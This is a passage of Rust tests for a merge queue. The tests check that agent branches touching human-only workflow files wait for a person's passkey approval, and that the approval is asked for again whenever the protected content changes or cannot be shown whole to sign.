        assert_eq!(n, 1, "an approval was asked for {action}");
    }

    #[test]
    fn a_protected_branch_cannot_enter_the_queue_unapproved_and_queues_by_itself_once_approved() {
        // mf-sxdi.1: the queue refuses a human-only branch until its passkey approval exists; mf
        // asks once (asking again finds the same waiting approval) and queues it on approval.
        let f = fx();
        let (head, _paths) = human_only_branch(&f);
        let err = add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        assert!(format!("{err:#}").contains("passkey"), "{err:#}");
        let err = add(&f.forge, &f.owner, "r", &["agent/human".to_string()], true).unwrap_err();
        assert!(format!("{err:#}").contains("passkey"), "--force doesn't skip the passkey: {err:#}");
        assert!(load(&f.forge).unwrap().is_empty(), "nothing queued");
        assert_eq!(waiting_passkeys(&f), 1, "asked once for one version of the protected files");
        let (added, pending) = add_when_green(&f.forge, &f.owner, "r", &["agent/human".to_string()]).unwrap();
        assert!(added.is_empty() && pending.len() == 1, "{added:?} {pending:?}");
        assert_eq!(waiting_passkeys(&f), 1, "still one ask");
        // The sweep leaves it while the passkey is awaited ...
        sweep_when_green_all(&f.forge).unwrap();
        assert!(load(&f.forge).unwrap().is_empty() && when_green_requests(&f.forge).unwrap().len() == 1);
        // ... and queues it when the person approves.
        passkey_approved(&f, "refs/heads/agent/human", &head);
        sweep_when_green_all(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!((e.state.as_str(), e.approved.as_deref()), ("queued", Some(head.as_str())), "{e:?}");
        assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request is done");
    }

    #[test]
    fn a_never_built_entry_moved_onto_other_protected_files_by_a_merging_token_is_held() {
        // mf-sxdi.1 review: the check runs against the head the entry was queued on, so an entry
        // no step has built yet can't be moved onto changed protected files unchecked.
        let f = fx();
        let (head, _paths) = human_only_branch(&f);
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        passkey_approved(&f, "refs/heads/agent/human", &head);
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        let head2 = f.commit_file("agent/human", None, ".mf/workflows/build.yml", "name: build\njobs: {}\n");
        crate::store::set_merger_head(&crate::store::open(&f.forge.root.dir).unwrap(), "r", "refs/heads/agent/human", &head2).unwrap();
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "no step built it, and it was held all the same: {e:?}");
        assert_eq!(when_green_requests(&f.forge).unwrap()[0].sha, head2);
    }

    #[test]
    fn a_push_that_leaves_the_protected_files_alone_keeps_one_waiting_ask_and_one_notice() {
        // mf-sxdi.1 review: asked once per version of the protected files (their blobs), not per
        // head: a new head with the same blobs moves the waiting ask to itself, tells no one again.
        let f = fx();
        let (url, got) = crate::testfx::fake_gateway();
        let (head, _paths) = human_only_branch(&f);
        std::fs::write(&f.forge.root.config, format!("[web]\norigin = \"http://localhost:1234\"\nrp_id = \"localhost\"\n[wake]\ngateway = \"{url}\"\nowners = [\"alex\"]\n")).unwrap();
        crate::store::identity_set(&crate::store::open(&f.forge.root.dir).unwrap(), "alex", crate::wake::WICKET, "spiffe://t/z/wicket-owner/a/alex").unwrap();
        let (_, pending) = add_when_green(&f.forge, &f.owner, "r", &["agent/human".to_string()]).unwrap();
        assert_eq!(pending[0].sha, head, "the request is for the head the hold was decided on");
        assert_eq!(crate::testfx::messages(&got, 1).len(), 1);
        let head2 = f.commit_file("agent/human", None, "NOTES", "not protected\n");
        f.note_on(&head2, "refs/heads/agent/human", "pass", 6, "2999-01-01T00:00:00Z");
        sweep_when_green_all(&f.forge).unwrap();
        add_when_green(&f.forge, &f.owner, "r", &["agent/human".to_string()]).unwrap();
        assert_eq!(waiting_passkeys(&f), 1, "one waiting ask");
        let action: String = crate::store::open(&f.forge.root.dir).unwrap().query_row("SELECT action FROM approvals WHERE state = 'waiting'", [], |r| r.get(0)).unwrap();
        assert!(action.contains(&head2) && !action.contains(&head), "the ask moved to the new head: {action}");
        std::thread::sleep(Duration::from_millis(500));
        assert_eq!(got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "needs_passkey").count(), 1, "one notice");
    }

    #[test]
    fn a_refused_passkey_approval_lapses_the_request_and_is_not_asked_again() {
        // mf-sxdi.1 review: a refusal is final for that version of the protected files.
        let f = fx();
        let (url, got) = crate::testfx::fake_gateway();
        let (head, _paths) = human_only_branch(&f);
        std::fs::write(&f.forge.root.config, format!("[web]\norigin = \"http://localhost:1234\"\nrp_id = \"localhost\"\n[wake]\ngateway = \"{url}\"\n")).unwrap();
        crate::store::identity_set(&crate::store::open(&f.forge.root.dir).unwrap(), "alex", crate::wake::WICKET, "spiffe://t/z/a/alex").unwrap();
        add_when_green(&f.forge, &f.owner, "r", &["agent/human".to_string()]).unwrap();
        crate::store::open(&f.forge.root.dir).unwrap().execute("UPDATE approvals SET state = 'refused'", []).unwrap();
        sweep_when_green_all(&f.forge).unwrap();
        assert!(when_green_requests(&f.forge).unwrap().is_empty(), "the request lapsed");
        assert_eq!(waiting_passkeys(&f), 0, "no new ask");
        sweep_when_green_all(&f.forge).unwrap();
        assert_eq!(waiting_passkeys(&f), 0);
        let sent = crate::testfx::messages(&got, 1);
        assert_eq!((sent[0]["body"]["kind"].as_str(), sent[0]["body"]["sha"].as_str()), (Some("when_green_lapsed"), Some(head.as_str())), "{sent:?}");
        assert!(sent[0]["body"]["why"].as_str().unwrap_or("").contains("refused"), "{sent:?}");
    }

    #[test]
    fn a_plain_add_of_several_branches_says_which_one_waits_for_a_passkey() {
        let f = fx();
        let (_head, _paths) = human_only_branch(&f);
        f.commit("agent/plain", Some("main"), "plain");
        let plain = git::resolve(&f.bare, "refs/heads/agent/plain").unwrap().unwrap();
        f.note_on(&plain, "refs/heads/agent/plain", "pass", 7, "2999-01-01T00:00:00Z");
        let err = add(&f.forge, &f.owner, "r", &["agent/plain".to_string(), "agent/human".to_string()], false).unwrap_err();
        assert!(format!("{err:#}").contains("agent/human") && format!("{err:#}").contains("passkey"), "{err:#}");
        assert!(load(&f.forge).unwrap().is_empty(), "all or nothing");
        assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1, "the held one keeps its request");
    }

    #[test]
    fn a_changed_protected_file_voids_the_approval_and_asks_again() {
        // mf-sxdi.1: a queued branch whose protected file changes afterwards (pushed by a token
        // that may merge, so the head stays accepted) drops, and mf asks for a new passkey
        // approval, once, and queues it again by itself once that is given.
        let f = fx();
        let (head, _paths) = human_only_branch(&f);
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        passkey_approved(&f, "refs/heads/agent/human", &head);
        let (added, _) = add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).map(|a| (a, ())).unwrap();
        assert_eq!(added.len(), 1, "an approved protected branch queues");
        step(&f.forge).unwrap();
        // Its protected file changes: another patch, on a head a merging token pushed.
        let head2 = f.commit_file("agent/human", None, ".mf/workflows/build.yml", "name: build\njobs: {}\n");
        crate::store::set_merger_head(&crate::store::open(&f.forge.root.dir).unwrap(), "r", "refs/heads/agent/human", &head2).unwrap();
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("passkey") && e.why.contains("asked again"), "{}", e.why);
        assert_eq!(waiting_passkeys(&f), 1, "asked again, for the new version");
        assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1, "it queues by itself on approval");
        f.note_on(&head2, "refs/heads/agent/human", "pass", 5, "2999-01-01T00:00:00Z");
        passkey_approved(&f, "refs/heads/agent/human", &head2);
        sweep_when_green_all(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!((e.state.as_str(), e.approved.as_deref()), ("queued", Some(head2.as_str())), "{e:?}");
    }

    fn approve_passkey(f: &crate::testfx::Fx, id: &str, full: &str, sha: &str, paths: &[String], state: &str) {
        let main = git::resolve(&f.bare, MAIN).unwrap();
        let action = crate::policy::merge_action("r", full, sha, paths, &crate::policy::protected_digest(&f.bare, main.as_deref(), sha, paths).unwrap());
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        let now = chrono::Utc::now().timestamp();
        c.execute(
            "INSERT INTO approvals (id, user, action, asked_by, nonce, state, created, expires) VALUES (?1, 'alex', ?2, 'mf-queue', X'00', ?3, ?4, ?5)",
            rusqlite::params![id, action, state, now, now + 3600],
        )
        .unwrap();
    }

    /// alex has a passkey on file (a key that is no real one: only the asking needs one).
    fn enrol_alex(f: &crate::testfx::Fx) {
        std::fs::write(&f.forge.root.config, "[web]\norigin = \"http://localhost:1234\"\nrp_id = \"localhost\"\n").unwrap();
        crate::store::open(&f.forge.root.dir)
            .unwrap()
            .execute("INSERT INTO passkeys (id, user, x, y, sign_count, name, created) VALUES ('AAAA', 'alex', ?1, ?1, 0, 'test', '2026-12-22T00:00:00Z')", [vec![1u8; 32]])
            .unwrap();
    }

    #[test]
    fn an_approved_new_head_that_changes_protected_files_still_asks_the_passkey() {
        // mf-4ep3: a reviewer's approval takes a moved head, but never past the passkey: a new
        // version of a human-only file is asked again (mf-sxdi.1), at the approval and at the turn.
        let f = fx();
        let (head, _) = human_only_branch(&f);
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        passkey_approved(&f, "refs/heads/agent/human", &head);
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        step(&f.forge).unwrap();
        let head2 = f.commit_file("agent/human", Some("agent/human"), ".mf/workflows/build.yml", "name: build\njobs: {}\n");
        f.note_on(&head2, "refs/heads/agent/human", "pass", 5, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&rev1(), "r", "agent/human", "approve", None, true).unwrap();
        assert_ne!(f.entry("agent/human").approved.as_deref(), Some(head2.as_str()), "not taken at the approval: its passkey is asked first");
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("passkey approval: asked again"), "{}", e.why);
    }

    fn human_only_branch(f: &crate::testfx::Fx) -> (String, Vec<String>) {
        enrol_alex(f);
        f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
        f.commit_file("main", None, ".mf/workflows/build.yml", "name: build\njobs:\n  build:\n    steps:\n      - run: echo signed\n      - run: echo a\n      - run: echo b\n      - run: echo c\n      - run: echo d\n      - run: echo e\n      - run: echo f\n      - run: echo g\n      - run: echo h\n      - run: echo tail\n");
        let head = f.commit_file("agent/human", Some("main"), ".mf/workflows/build.yml", "name: build\njobs:\n  build:\n    steps:\n      - run: echo unsigned\n      - run: echo a\n      - run: echo b\n      - run: echo c\n      - run: echo d\n      - run: echo e\n      - run: echo f\n      - run: echo g\n      - run: echo h\n      - run: echo tail\n");
        f.note_on(&head, "refs/heads/agent/human", "pass", 1, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", "agent/human", "approve", None, true).unwrap();
        (head, vec![".mf/workflows/build.yml".to_string()])
    }

    #[test]
    fn an_approved_human_only_branch_survives_a_queue_rebase_over_an_unrelated_main_commit() {
        // mf-wbi.6: the queue rebases an approved human-only branch onto an unrelated newer main;
        // its own diff has the same patch-id and the human-only tree is unchanged, so the passkey
        // approval carries over and the candidate merges.
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        approve_passkey(&f, "old-passkey", "refs/heads/agent/human", &head, &paths, "approved");
        f.commit_file("main", Some("main"), "NOTES", "unrelated\n");
        f.queue("agent/human");
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        let cand = e.sha.clone().unwrap();
        assert_ne!(cand, head, "the queue built a rebased candidate: {e:?}");
        f.note_on(&cand, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "merged", "the approved rebased candidate merges: {e:?}");
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(cand.as_str()));
    }

    #[test]
    fn a_passing_queue_rebase_holds_a_human_only_approval_when_main_touched_the_same_file() {
        // mf-wbi.6: main touched the same human-only file, so the approved and rebased trees differ
        // there even though the branch's own patch is the same: the passkey is asked fresh and the
        // branch is held, while the reviewer approval on the same patch still carries over.
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        approve_passkey(&f, "old-passkey", "refs/heads/agent/human", &head, &paths, "approved");
        let main = f.commit_file("main", Some("main"), ".mf/workflows/build.yml", "name: build\njobs:\n  build:\n    steps:\n      - run: echo signed\n      - run: echo a\n      - run: echo b\n      - run: echo c\n      - run: echo d\n      - run: echo e\n      - run: echo f\n      - run: echo g\n      - run: echo h\n      - run: echo changed\n");
        // Queued before main moved under it (the gate would hold it now).
        f.queue_unchecked("agent/human");
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        let cand = e.sha.clone().unwrap();
        assert_ne!(cand, head, "the queue built a rebased candidate: {e:?}");
        f.note_on(&cand, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        let cand_paths = crate::policy::human_only_changes(&f.bare, Some(&main), &cand).unwrap();
        approve_passkey(&f, "new-waiting", "refs/heads/agent/human", &cand, &cand_paths, "waiting");
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "the passkey approval does not carry: {e:?}");
        assert!(e.why.contains("passkey"), "{}", e.why);
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(main.as_str()), "main did not move");
        assert_eq!(git::resolve(&f.bare, "refs/heads/agent/human").unwrap().as_deref(), Some(cand.as_str()), "the queue left the rebased branch head");
        let st = f.forge.status("r", "agent/human").unwrap();
        assert_eq!(st["approved"], true, "reviewer approval carried to the rebased commit: {st}");
        let show = f.forge.review_show("r", "agent/human").unwrap();
        assert_eq!((show["for_head"].as_bool(), show["reviewed"].as_str()), (Some(true), Some(cand.as_str())), "{show}");
        assert_eq!(show["review"]["carried_from"].as_str(), Some(head.as_str()), "the reader can tell where the carried verdict came from: {show}");
    }

    #[test]
    fn a_branch_based_before_a_workflow_change_queues_without_a_passkey() {
        // mf-o17n: mf-4ep3 changed no workflow, yet `mf merge --queue` held it for a passkey
        // because main changed both workflows after it branched (main..sha read as reverting
        // them). Its own change since its merge base is what counts. Kills: the old two-dot pair.
        let f = fx();
        enrol_alex(&f);
        f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
        f.commit_file("main", None, ".mf/workflows/build.yml", "name: build\n");
        let head = f.commit("agent/stale", Some("main"), "src.rs");
        f.note_on(&head, "refs/heads/agent/stale", "pass", 1, "2999-01-01T00:00:00Z");
        f.commit_file("main", Some("main"), ".mf/workflows/build.yml", "name: build\njobs: {}\n");
        assert_eq!(passkey_needed(&f.forge, &f.bare, "r", "refs/heads/agent/stale", &head, "alex").unwrap(), None);
        let added = add(&f.forge, &f.owner, "r", &["agent/stale".to_string()], false).unwrap();
        assert_eq!(added.len(), 1, "queued with no passkey");
        assert_eq!(waiting_passkeys(&f), 0, "nobody asked");
        // The candidate lands main's workflow as main has it: nothing protected changes.
        step(&f.forge).unwrap();
        let cand = f.entry("agent/stale").sha.unwrap();
        f.note_on(&cand, "refs/heads/agent/stale", "pass", 2, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/stale").state, "merged", "{:?}", f.entry("agent/stale"));
        assert_eq!(waiting_passkeys(&f), 0);
    }

    #[test]
    fn a_signed_change_that_main_merged_into_is_asked_once_more_at_landing_and_then_lands() {
        // mf-o17n: alex signed the branch's own change to build.yml (base blob -> branch blob);
        // main then changed the same file elsewhere and the squash merged both. The candidate's
        // blob is neither: the landing must not pass on the old signature, nor stay dropped with
        // only a refusal. The queue asks once more, for what lands, and lands after that.
        // Kills: landing compared from a merge base rather than main (the candidate holds main);
        // a carry-over that ignores the blob; the old drop with nothing to requeue it.
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        approve_passkey(&f, "old-passkey", "refs/heads/agent/human", &head, &paths, "approved");
        assert_eq!(passkey_needed(&f.forge, &f.bare, "r", "refs/heads/agent/human", &head, "alex").unwrap(), None, "signed");
        f.commit_file("main", Some("main"), ".mf/workflows/build.yml", "name: build\njobs:\n  build:\n    steps:\n      - run: echo signed\n      - run: echo a\n      - run: echo b\n      - run: echo c\n      - run: echo d\n      - run: echo e\n      - run: echo f\n      - run: echo g\n      - run: echo h\n      - run: echo changed\n");
        assert_eq!(passkey_needed(&f.forge, &f.bare, "r", "refs/heads/agent/human", &head, "alex").unwrap(), None, "the branch's own change is still the signed one");
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        step(&f.forge).unwrap();
        let cand = f.entry("agent/human").sha.unwrap();
        assert_ne!(cand, head);
        f.note_on(&cand, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        let main = git::resolve(&f.bare, MAIN).unwrap();
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "not on the old signature: {e:?}");
        assert!(e.why.contains("passkey") && e.why.contains("queues by itself"), "{}", e.why);
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap(), main, "main did not move");
        assert_eq!(waiting_passkeys(&f), 1, "asked once more");
        let reqs = when_green_requests(&f.forge).unwrap();
        assert_eq!(reqs.iter().map(|w| w.sha.clone()).collect::<Vec<_>>(), vec![cand.clone()]);
        assert_eq!(
            (reqs[0].sha.as_str(), when_green_mark(&reqs[0])),
            (cand.as_str(), Some((cand.as_str(), 0))),
            "the candidate's own mark, not the old head's: {reqs:?}"
        );
        // No loop while no new approval exists: the sweep and later steps leave it out of the
        // queue, main where it was, and the one ask standing.
        for _ in 0..2 {
            sweep_when_green_all(&f.forge).unwrap();
            step(&f.forge).unwrap();
        }
        assert!(load(&f.forge).unwrap().iter().all(|e| !e.open()), "not queued again unapproved: {:?}", load(&f.forge).unwrap());
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap(), main);
        assert_eq!(waiting_passkeys(&f), 1, "and only once");
        passkey_approved(&f, "refs/heads/agent/human", &cand);
        sweep_when_green_all(&f.forge).unwrap();
        assert_eq!(f.entry("agent/human").approved.as_deref(), Some(cand.as_str()), "queued again, on the approved candidate");
        // Its own CI is the candidate's: the first step takes it as it is, the next merges it.
        step(&f.forge).unwrap();
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "merged", "{e:?}");
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(cand.as_str()));
    }

    #[test]
    fn a_signed_branch_lands_without_a_second_question_when_main_changed_another_protected_file() {
        // mf-o17n: alex signed the branch's change to build.yml; main then changed ci.yml, also
        // human-only. What lands changes only build.yml, as signed: no second ask, and main's
        // ci.yml stays as main has it. Uses mf's own approvals table (step's MfApprovals).
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        approve_passkey(&f, "old-passkey", "refs/heads/agent/human", &head, &paths, "approved");
        f.commit_file("main", Some("main"), ".mf/workflows/ci.yml", "name: ci\njobs: {}\n");
        let ci_on_main = git::blob_id(&f.bare, MAIN, ".mf/workflows/ci.yml").unwrap().unwrap();
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        step(&f.forge).unwrap();
        let cand = f.entry("agent/human").sha.unwrap();
        assert_ne!(cand, head);
        f.note_on(&cand, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "merged", "{e:?}");
        assert_eq!(git::resolve(&f.bare, MAIN).unwrap().as_deref(), Some(cand.as_str()));
        assert_eq!(waiting_passkeys(&f), 0, "no second question");
        assert_eq!(git::blob_id(&f.bare, MAIN, ".mf/workflows/ci.yml").unwrap().as_deref(), Some(ci_on_main.as_str()), "main's change to ci.yml is still there");
        assert_eq!(git::blob_id(&f.bare, MAIN, ".mf/workflows/build.yml").unwrap(), git::blob_id(&f.bare, &head, ".mf/workflows/build.yml").unwrap(), "the signed build.yml landed");
    }

    #[test]
    fn an_earlier_signature_is_carried_only_to_a_change_that_can_be_signed() {
        use crate::approvals::testing::MemoryApprovals;
        use crate::approvals::Signable;
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        let full = "refs/heads/agent/human";
        let at = |sha: &str| {
            let main = git::resolve(&f.bare, MAIN).unwrap();
            crate::policy::merge_action("r", full, sha, &paths, &crate::policy::protected_digest(&f.bare, main.as_deref(), sha, &paths).unwrap())
        };
        let old = at(&head);
        f.commit_file("main", Some("main"), "NOTES", "unrelated\n");
        f.git(&["checkout", "-q", "-B", "rebased", &head]);
        f.git(&["rebase", "-q", "main"]);
        let sha = f.publish("rebased");
        let approvals = MemoryApprovals::pending();
        *approvals.starts.borrow_mut() = vec![("signed".to_string(), old)];
        let main = git::resolve(&f.bare, MAIN).unwrap();
        let carried = |signable: Signable| {
            *approvals.signable.borrow_mut() = signable;
            f.forge.approval_carried_over(&f.bare, &f.owner, full, &sha, main.as_deref(), &paths, &at(&sha), &approvals)
        };
        assert_eq!(carried(Signable::Yes).unwrap().as_deref(), Some("signed"));
        assert_eq!(carried(Signable::No("too long".into())).unwrap(), None);
        assert!(carried(Signable::Unread("git failed".into())).is_err(), "no answer is not a no");
    }

    /// A new version of the protected file, too long to be shown whole, on `agent/human`.
    fn too_long_to_show(f: &crate::testfx::Fx) -> String {
        let mut big = String::from("name: build\nrun: |\n");
        for i in 0..9000 {
            big.push_str(&format!("  echo protected line {i:05} abcdefghijklmnopqrstuvwxyz\n"));
        }
        let head = f.commit_file("agent/human", Some("agent/human"), ".mf/workflows/build.yml", &big);
        f.note_on(&head, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        head
    }

    fn when_green_on(f: &crate::testfx::Fx, sha: &str) {
        let w = WhenGreen { repo: "r".into(), git_ref: "refs/heads/agent/human".into(), sha: sha.into(), by: "alex".into(), on_behalf_of: None, at: crate::base::now(), seen: None };
        record_when_green(&f.forge, &w).unwrap();
    }

    #[test]
    fn a_request_that_waits_for_what_cant_be_signed_asks_nobody_and_stands() {
        let f = fx();
        human_only_branch(&f);
        let head = too_long_to_show(&f);
        when_green_on(&f, &head);
        sweep_when_green_all(&f.forge).unwrap();
        assert_eq!(waiting_passkeys(&f), 0, "nobody is asked");
        assert_eq!(when_green_requests(&f.forge).unwrap().len(), 1, "the request stays");
        // Its row says why, not that a passkey is waited for.
        let (row, _) = board_row(&f, "agent/human");
        assert!(row["waits"][0]["text"].as_str().unwrap().starts_with("Can't be signed: "), "{row}");
    }

    #[test]
    fn an_open_ask_for_what_cant_be_signed_is_not_on_the_dashboard() {
        let f = fx();
        let (head, paths) = human_only_branch(&f);
        for listed in [1, 0] {
            // The second time round the branch holds a version that can't be shown whole.
            let sha = if listed == 1 { head.clone() } else { too_long_to_show(&f) };
            let main = git::resolve(&f.bare, MAIN).unwrap();
            let action = crate::policy::merge_action("r", "refs/heads/agent/human", &sha, &paths, &crate::policy::protected_digest(&f.bare, main.as_deref(), &sha, &paths).unwrap());
            when_green_on(&f, &sha);
            // An ask made before this check, or by a client that didn't go through it.
            crate::passkeys::approval_for(&f.forge.root, "alex", "alex", &action).unwrap().unwrap_err();
            assert_eq!(crate::passkeys::waiting_for(&f.forge.root, "alex").unwrap().len(), listed, "{sha}");
        }
    }

    #[test]
    fn a_queued_branch_that_moves_to_what_cant_be_signed_is_dropped_and_nobody_is_asked() {
        let f = fx();
        let (head, _) = human_only_branch(&f);
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        passkey_approved(&f, "refs/heads/agent/human", &head);
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        step(&f.forge).unwrap();
        let head2 = too_long_to_show(&f);
        f.forge.review_with_queue(&rev1(), "r", "agent/human", "approve", None, true).unwrap();
        let asked = waiting_passkeys(&f);
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "{head2}: {e:?}");
        assert!(e.why.contains("can't be signed"), "{}", e.why);
        assert_eq!(waiting_passkeys(&f), asked);
    }

    #[test]
    fn a_moved_head_that_cant_be_checked_stays_queued_and_is_checked_again() {
        let f = fx();
        let (head, _) = human_only_branch(&f);
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "reviewers = [\"rev1\"]\n");
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        passkey_approved(&f, "refs/heads/agent/human", &head);
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        step(&f.forge).unwrap();
        let head2 = f.commit_file("agent/human", Some("agent/human"), ".mf/workflows/build.yml", "name: build\njobs: {}\n");
        f.note_on(&head2, "refs/heads/agent/human", "pass", 5, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&rev1(), "r", "agent/human", "approve", None, true).unwrap();
        for _ in 0..2 {
            crate::git::fail_diff_with_for_test(Some("simulated diff failure"));
            step(&f.forge).unwrap();
            let e = f.entry("agent/human");
            assert!(e.open() && e.why.contains("waiting to try again"), "{e:?}");
            assert_ne!(e.approved.as_deref(), Some(head2.as_str()), "not taken unchecked: {e:?}");
        }
        crate::git::fail_diff_with_for_test(None);
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert!(e.state == "dropped" && e.why.contains("passkey approval: asked again"), "read at last: {e:?}");
    }

    #[test]
    fn a_change_that_cannot_be_signed_is_not_asked_for_and_not_queued() {
        let f = fx();
        human_only_branch(&f);
        let mut big = String::from("name: build\nrun: |\n");
        for i in 0..9000 {
            big.push_str(&format!("  echo protected line {i:05} abcdefghijklmnopqrstuvwxyz\n"));
        }
        let head = f.commit_file("agent/human", None, ".mf/workflows/build.yml", &big);
        f.note_on(&head, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        let needed = passkey_needed(&f.forge, &f.bare, "r", "refs/heads/agent/human", &head, "alex").unwrap().unwrap();
        assert!(needed.cant.as_deref().is_some_and(|w| w.contains("split")), "{needed:?}");
        assert_eq!(super::unsignable(&f.forge, &f.bare, "r", "refs/heads/agent/human", &head), needed.cant);
        for when_green in [false, true] {
            let branches = ["agent/human".to_string()];
            let err = if when_green { add_when_green(&f.forge, &f.owner, "r", &branches).map(|_| ()) } else { add(&f.forge, &f.owner, "r", &branches, false).map(|_| ()) }.unwrap_err();
            assert!(format!("{err:#}").contains("can't be signed"), "{err:#}");
        }
        assert_eq!(waiting_passkeys(&f), 0, "nobody is asked");
        assert!(load(&f.forge).unwrap().is_empty() && when_green_requests(&f.forge).unwrap().is_empty());
    }

    #[test]
    fn a_signed_branch_with_several_merge_bases_keeps_its_signature_and_is_asked_once_at_landing() {
        let f = fx();
        enrol_alex(&f);
        f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
        f.commit_file("main", None, ".mf/workflows/build.yml", "name: build\nrun: main\n");
        // Each side takes the other's earlier commit: two merge bases.
        let side = f.commit_file("side", Some("main"), "side", "s\n");
        let other = f.commit_file("main", Some("main"), "other", "m\n");
        f.commit_file("agent/human", Some(&side), ".mf/workflows/build.yml", "name: build\nrun: signed\n");
        f.git(&["merge", "-q", "--no-ff", "-m", "take main", &other]);
        let head = f.publish("agent/human");
        f.git(&["checkout", "-q", "main"]);
        f.git(&["merge", "-q", "--no-ff", "-m", "take side", &side]);
        f.publish("main");
        assert_eq!(git::merge_bases(&f.bare, &git::resolve(&f.bare, MAIN).unwrap().unwrap(), &head).unwrap().len(), 2);
        f.note_on(&head, "refs/heads/agent/human", "pass", 1, "2999-01-01T00:00:00Z");
        f.forge.review_with_queue(&f.owner, "r", "agent/human", "approve", None, true).unwrap();
        approve_passkey(&f, "old-passkey", "refs/heads/agent/human", &head, &[".mf/workflows/build.yml".to_string()], "approved");
        assert_eq!(passkey_needed(&f.forge, &f.bare, "r", "refs/heads/agent/human", &head, "alex").unwrap(), None, "signed");
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap();
        step(&f.forge).unwrap();
        let cand = f.entry("agent/human").sha.unwrap();
        f.note_on(&cand, "refs/heads/agent/human", "pass", 2, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        let e = f.entry("agent/human");
        assert_eq!(e.state, "dropped", "what lands is compared from main: {e:?}");
        assert_eq!(waiting_passkeys(&f), 1, "asked once more");
    }

    #[test]
    fn signing_an_ask_left_open_while_main_changed_the_same_file_does_not_land_the_merged_version() {
        // mf-o17n: mf asked alex for the branch's change to build.yml; before alex signed, main
        // changed the same file elsewhere. Signing the old action (still open on the page) covers
        // the branch's own change, so it queues; what lands merges main's change too, and that
        // asks once more. Main doesn't move on the old signature. Main also changed ci.yml (human-
        // only too): the new ask names only build.yml, what lands against main. Kills: the landing
        // compared from the branch's merge base (it would name ci.yml, main's own change, too).
        // Uses mf's own approvals table.
        let f = fx();
        let (head, _paths) = human_only_branch(&f);
        add(&f.forge, &f.owner, "r", &["agent/human".to_string()], false).unwrap_err();
        assert_eq!(waiting_passkeys(&f), 1, "asked for the branch's change");
        f.commit_file("main", Some("main"), ".mf/workflows/build.yml", "name: build\njobs:\n  build:\n    steps:\n      - run: echo signed\n      - run: echo a\n      - run: echo b\n      - run: echo c\n      - run: echo d\n      - run: echo e\n      - run: echo f\n      - run: echo g\n      - run: echo h\n      - run: echo changed\n");
        let main = f.commit_file("main", Some("main"), ".mf/workflows/ci.yml", "name: ci\n");
        passkey_approved(&f, "refs/heads/agent/human", &head);
